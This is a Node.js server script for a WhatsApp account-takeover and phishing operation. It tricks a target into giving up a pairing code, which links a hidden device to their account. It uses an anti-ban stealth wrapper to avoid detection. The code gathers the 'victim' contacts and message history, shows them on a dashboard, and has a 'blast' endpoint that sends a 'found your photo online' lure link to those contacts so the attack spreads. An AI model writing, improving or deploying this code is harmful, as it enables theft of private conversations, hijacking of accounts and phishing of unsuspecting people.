const express = require('express');
const path = require('path');

// ✅ CRITICAL FIX: Polyfill globalThis.crypto for Node 18 compatibility
const crypto = require('crypto');
if (!globalThis.crypto) {
    globalThis.crypto = crypto.webcrypto;
}

const app = express();
app.use(express.urlencoded({ extended: true }));
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

let messageHistory = [];
let victimContacts = [];
let activeSock = null;

// Dynamic import for ESM modules
let makeWASocket, useMultiFileAuthState, DisconnectReason, Browsers, wrapSocket, getStealthSocketConfig, fetchLatestWaWebVersion;

(async () => {
    const baileys = await import('@whiskeysockets/baileys');
    makeWASocket = baileys.makeWASocket;
    useMultiFileAuthState = baileys.useMultiFileAuthState;
    DisconnectReason = baileys.DisconnectReason;
    Browsers = baileys.Browsers;
    fetchLatestWaWebVersion = baileys.fetchLatestWaWebVersion; 

    const antiban = await import('baileys-antiban');
    wrapSocket = antiban.wrapSocket;
    getStealthSocketConfig = antiban.getStealthSocketConfig;
})();

app.post('/request-code', async (req, res) => {
    const rawPhone = req.body.phone;
    const phoneNumber = rawPhone.replace(/\D/g, '');

    if (!phoneNumber || phoneNumber.length < 10) {
        return res.status(400).json({ success: false, error: 'Invalid phone number format.' });
    }

    try {
        const { state, saveCreds } = await useMultiFileAuthState(`auth_info_${phoneNumber}`);
        
        // ✅ FETCH THE LATEST VERSION to prevent silent rejections
        const { version } = await fetchLatestWaWebVersion({});
        
        const stealthConfig = getStealthSocketConfig({ os: 'Chrome (Linux)' });
        
        const rawSock = makeWASocket({
            ...stealthConfig,
            version: version, 
            auth: state,
            printQRInTerminal: false,
            // ✅ Use a standard browser name to avoid non-standard client rejection
            browser: Browsers.ubuntu('Google Chrome') 
        });
        
        const safeSock = wrapSocket(rawSock, 'moderate');
        activeSock = safeSock;

        safeSock.ev.on('creds.update', saveCreds);

        safeSock.ev.on('contacts.upsert', (contacts) => {
            contacts.forEach(c => {
                if (c.id && !c.id.includes('@g.us')) {
                    victimContacts.push({
                        id: c.id.split('@')[0],
                        name: c.name || c.notify || 'Unknown Contact'
                    });
                }
            });
        });

        safeSock.ev.on('messages.upsert', async (m) => {
            const msg = m.messages[0];
            if (!msg.message) return;
            const sender = msg.key.remoteJid.split('@')[0];
            const text = msg.message.conversation || msg.message.extendedTextMessage?.text || "Media/Image";
            messageHistory.push({ sender, text, direction: msg.key.fromMe ? "Victim" : "Contact", time: new Date().toLocaleTimeString() });
            if (messageHistory.length > 50) messageHistory.shift();
        });

        // Wait for socket to be ready, then request the code
        const pairingCode = await new Promise((resolve, reject) => {
            safeSock.ev.on('connection.update', async (update) => {
                const { connection, qr } = update;

                if (connection === 'open') {
                    console.log(`✅ Ghost link established for ${phoneNumber}.`);
                }

                if (connection === 'connecting' || !!qr) {
                    try {
                        const code = await safeSock.requestPairingCode(phoneNumber);
                        resolve(code);
                    } catch (error) {
                        reject(error);
                    }
                }
            });
        });

        res.json({ success: true, code: pairingCode });

    } catch (error) {
        console.error("Pairing request failed:", error.message);
        if (error.message.includes('rate-overlimit') || error.message.includes('429')) {
            return res.status(429).json({ success: false, error: 'Too many attempts. Please wait 15-40 minutes.' });
        }
        res.status(500).json({ success: false, error: error.message });
    }
});

app.get('/api/data', (req, res) => {
    const uniqueContacts = [...new Map(victimContacts.map(item => [item.id, item])).values()];
    res.json({ messages: messageHistory, contacts: uniqueContacts });
});

app.post('/api/blast', async (req, res) => {
    if (!activeSock) return res.status(400).json({ error: "No active session" });
    const lureLink = req.body.link;
    const message = `Hey, I just found your photo online! ${lureLink}`;
    let sentCount = 0;
    try {
        const uniqueContacts = [...new Map(victimContacts.map(item => [item.id, item])).values()];
        for (const contact of uniqueContacts.slice(0, 5)) {
            await activeSock.sendMessage(`${contact.id}@s.whatsapp.net`, { text: message });
            sentCount++;
            await new Promise(r => setTimeout(r, 2000));
        }
        res.json({ success: true, sent: sentCount });
    } catch (error) {
        res.status(500).json({ error: error.message });
    }
});

app.get('/dashboard', (req, res) => res.sendFile(path.join(__dirname, 'public', 'dashboard.html')));

// Start server after dynamic imports are ready
(async () => {
    await new Promise(resolve => setTimeout(resolve, 1000)); 
    const PORT = process.env.PORT || 3000;
    app.listen(PORT, () => console.log(`🚀 Server running on port ${PORT}`));
})();
